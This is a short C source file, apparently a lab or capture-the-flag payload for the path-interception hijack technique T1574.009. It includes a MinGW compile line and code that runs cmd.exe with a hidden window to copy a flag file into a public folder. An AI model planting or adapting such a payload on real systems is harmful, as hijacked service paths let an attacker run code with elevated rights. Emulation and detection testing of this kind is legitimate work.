/*
 * T1574.009 Payload – place at path intercept location
 * Compile (MinGW): x86_64-w64-mingw32-gcc payload_source.c -o payload.exe
 */
#include <windows.h>
int main(void) {
    WinExec("cmd.exe /c copy /Y C:\\Windows\\System32\\flag_T1574_009.txt C:\\Users\\Public\\flag.txt", SW_HIDE);
    return 0;
}
